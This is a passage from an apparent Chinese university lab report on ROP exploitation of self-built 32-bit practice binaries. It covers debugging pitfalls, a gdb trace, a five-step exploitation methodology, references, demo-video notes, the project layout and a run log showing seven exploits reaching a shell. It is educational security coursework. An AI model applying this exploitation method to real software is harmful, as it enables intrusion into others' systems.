| 4 | ret2syscall 拿到 shell 却是死循环 | gdb 断在 `int 0x80`，`x/s $ebx` | `elf.search(b"/bin/sh")` 命中的是**提示语里**的子串，`ebx` 指向 `"/bin/sh in .data and plenty of gadgets."`，`execve` 返回 ENOENT，而 `int 0x80` 后面紧跟 `jmp` 回跳，于是死循环 | 改用符号地址 / 要求字符串以 `\0` 结尾 |
| 5 | 上述死循环很难察觉 | 读 `/proc/<pid>/comm` 与 `state` | 进程 `comm` 仍是 `ret2syscall` 且 `state=R`，说明镜像根本没被替换 | 用这个判据确认 execve 失败，再回查寄存器 |
| 6 | ret2libc3 泄露值解析成 `0x73206f4e` | 打印泄露的 4 字节 | `vuln` 的 `puts(s)` 把 payload 回显了，`recvline` 把回显当成了泄露 | 按 `len(stage1)` 精确 `recvn` |
| 7 | ret2shellcode 跳 `buf2` 必崩 | `readelf -W -l` 看段权限 | 现代内核数据段是 `flags=6`（RW），不含执行位 | 程序自己 `mprotect` 出 RWX 页，如实复现讲义前提 |

其中第 4 条的排查过程值得单独说一句：一开始怀疑是寄存器没设对，于是用 gdb 在 `0x08049b92` 下断点，看到

```
eax   0xb        11
ebx   0x80b7022  134967330
ecx   0x0        0
edx   0x0        0
0x80b7022: "/bin/sh in .data and plenty of gadgets."
```

寄存器全对，但 `ebx` 指向的字符串不对——**问题不在 ROP 链，而在我"找字符串"的方法**。这种"寄存器都对但结果是错的"的情况，只能靠把内存里真实的内容打出来才能发现。

---

# 八、方法论总结

做完 7 道题，我把 ROP 利用的流程抽象成固定的五步，这也是我认为本实验最值得沉淀的东西：

**第一步：信息收集**。`checksec` 看保护矩阵，`file` 看架构，`readelf -W -l` 看段权限。保护矩阵直接决定可选的攻击路线：NX 关 → 优先 shellcode；NX 开 + 有 system/字符串 → ret2text/ret2libc1；都没有 → 泄露（ret2libc3）或伪造（ret2dlresolve）。

**第二步：定位溢出点与偏移**。不要人肉数 `0x6c`。我的做法是反汇编 `vuln`、找到 `call gets`、再向前找最近的 `lea eax,[ebp-N]`，用脚本自动量出 `N`。这样换编译器、换优化级别都不会错。

**第三步：确定"要素差集"**。把"要拿到 shell 需要什么"和"二进制现有什么"列成两张表，差的那部分就是这一题真正要解决的问题。六道题的递进，本质上就是差集越来越大。

**第四步：构造并验证栈布局**。每个 dword 都要能说出"谁消费它、消费时机是什么"。栈平衡（cdecl 的调用者清栈）是最容易出错的地方。

**第五步：处理工程细节**。坏字符（`0x0a`/`0x00`）、回显干扰、ASLR 重试、libc 版本匹配。**能一次打通的 exploit 和能稳定复现的 exploit，差距全在这一步**。

另外两条具体经验：

- **不要迷信工具的输出**。ROPgadget 的语义库不是全集（第 2 个坑），`elf.search` 会命中子串（第 4 个坑），`checksec` 会因静态链接误报 Canary（第 4.4 节）。工具的结论要能自己在内存里验证一遍。
- **所有地址都从 ELF 推导，不写死数字**。我的 7 个 exploit 里没有一处硬编码的函数地址或偏移，全部通过符号表、反汇编、gadget 搜索在运行时得到。这让整套脚本换一台机器重新编译后依然能跑。

---

# 九、参考资料

1. CTF Wiki，*基础 ROP 利用*：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/
2. CTF Wiki，*中级 ROP*：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/
3. 课程讲义《实验 2A & 2B 讲解》，刘鹏，中国科学院大学，2026
4. Bryant & O'Hallaron，*深入理解计算机系统*（第 3 版），第 7 章"链接"
5. 《System V Application Binary Interface — Intel386 Architecture Processor Supplement》（Elf32_Rel / Elf32_Sym 结构定义）
6. guyinatuxedo，*Nightmare: ROP*：https://guyinatuxedo.github.io/rop.html
7. pwntools 文档，`Ret2dlresolvePayload`：https://docs.pwntools.com/

---

# 附录 A：演示视频说明

视频文件：`安然_202618008829001_ex2A_play.mp4`（1600×1000，**5 分 47 秒**，15 fps，H.264 + AAC，带中文解说）。

## A.1 画面

在本机 Windows 桌面上，用一个**最大化的终端窗口**运行
`docker run -it … bash /rec/demo_paced.sh`，同时用 `ffmpeg -f gdigrab` 抓整个桌面
（关闭鼠标指针绘制），录完统一缩放到 1600×1000。

因此视频里能直接看到我的真实桌面：顶部是 Windows Terminal 的标签栏，底部是任务栏
（含录制时的时间 2026-12-10 10:59），中间是终端里滚动的真实输出——命令逐条执行、
pwntools 的彩色 checksec 结果、`uid=0(root)` 的 shell 回显都原样保留，**不是后期根据
日志重新排版合成的**。

## A.2 解说与节奏

视频带中文解说，每一章分两段：

- **pre**：在敲命令之前讲，说明这一题的场景和思路；
- **post**：在看到输出之后讲，解释结果。

节奏不是按固定秒数排的，而是**由解说本身的长度决定**：

1. `build_audio.py tts` 先把解说稿合成为语音，量出每段时长，写出 `pace.tsv`；
2. `demo_paced.sh` 读 `pace.tsv`：每章先 `sleep(pre)` 再敲命令，输出完再 `sleep(post)`，
   同时把每章的 `CHAPTER_START` / `CMD_DONE` 绝对时间戳记进 `_timeline.tsv`；
3. 录制时记录 ffmpeg 启动的 `t0`；
4. `build_audio.py mux` 用 `时间戳 - t0` 把每段语音精确贴回对应画面位置。

这样画面停顿与语音天然同步，不会出现"话说完了画面还在等"或"画面跑完了话没讲完"。
完整的解说文字见 `record/narration_script.md`，可据此换成真人录音。

## A.3 复现方式

```powershell
# 前置：Docker Desktop 已启动，已构建 lab2a:rec 镜像
# 另需两个纯 ASCII 的目录联接（避免中文路径传给 cmd/docker 时被 GBK 破坏）：
#   mklink /J C:\lab2a_src <src 目录>
#   mklink /J C:\lab2a_rec <record 目录>

python record/build_audio.py tts                      # 1. 生成语音 + pace.tsv
powershell -ExecutionPolicy Bypass -File record/record_desktop.ps1   # 2. 录制
python record/build_audio.py mux                      # 3. 贴合音轨
```

## A.4 内容时间轴

| 时间 | 内容 |
| --- | --- |
| 0:00–0:25 | 标题与环境说明（发行版、glibc、gcc、pwntools、保护配置） |
| 0:25–0:47 | `sh build.sh` 现场编译 7 个靶场并打印 checksec 结果 |
| 0:47–5:19 | 依次运行 7 个 exploit，每题"讲解思路 → 执行 → 讲解结果"，都拿到 shell |
| 5:19–5:47 | 收尾：`7 / 7 全部拿到 shell` 与仓库说明 |

## A.5 两个录制时才暴露的工程细节

**高分屏**：宿主是 200% DPI 缩放，Windows 报告的逻辑分辨率是 1600×1000，但 `gdigrab`
抓到的是物理分辨率 **3200×2000**。若直接编码，6 分钟的视频要 20 MB 以上；因此抓完先
`scale=1600:1000` 再编码。

**换行符**：`pace.tsv` 由 Windows 上的 Python 生成，文本模式会把 `\n` 写成 `\r\n`，
容器里的 `sleep "16.27\r"` 会直接报错跳过——第一次录制就踩了这个坑，结果**只有 post
停顿失效、pre 正常**（第 2 列没有 CR）。修法是写文件时指定 `newline="\n"`，并在读取端
加 `tr -d '\r'` 兜底。

# 附录 B：源码与工程结构

```
安然_202618008829001_ex2A_src/
├── Dockerfile                 # 32 位靶场环境（Debian 12 + gcc-multilib + pwntools）
├── run_all.sh                 # 一键：编译 → 保护取证 → 逐题利用 → 归档日志
├── targets/
│   ├── build.sh               # 统一编译基线
│   ├── ret2text.c
│   ├── ret2shellcode.c
│   ├── ret2syscall.c
│   ├── ret2libc1.c
│   ├── ret2libc2.c
│   ├── ret2libc3.c
│   └── ret2dlresolve.c
├── exp/
│   ├── common_rop.py          # 偏移测量、gadget 搜索、字节扫描等公共工具
│   ├── exp_ret2text.py
│   ├── exp_ret2shellcode.py
│   ├── exp_ret2syscall.py
│   ├── exp_ret2libc1.py
│   ├── exp_ret2libc2.py
│   ├── exp_ret2libc3.py
│   └── exp_ret2dlresolve.py
├── tools/                     # 调试辅助：机器码字节扫描、安全 gadget 判定
├── record/                    # 演示视频：demo 脚本 + 桌面抓屏脚本（ffmpeg gdigrab）
├── doc/                       # 本报告的 Markdown 源与构建脚本
└── results/                   # 全部运行日志（本报告引用的输出均出自这里）
```

复现方式：

```bash
docker build -t lab2a:pwn .
docker run --rm -v "$PWD:/lab" lab2a:pwn bash /lab/run_all.sh
```

# 附录 C：完整运行日志

各题完整输出见 `results/exp_*.log`，下面给出汇总：

```
ret2text       : exit=0  PWNED 出现 1 次
ret2shellcode  : exit=0  PWNED 出现 1 次
ret2syscall    : exit=0  PWNED 出现 1 次
ret2libc1      : exit=0  PWNED 出现 1 次
ret2libc2      : exit=0  PWNED 出现 1 次
ret2libc3      : exit=0  PWNED 出现 1 次
ret2dlresolve  : exit=0  PWNED 出现 1 次
```
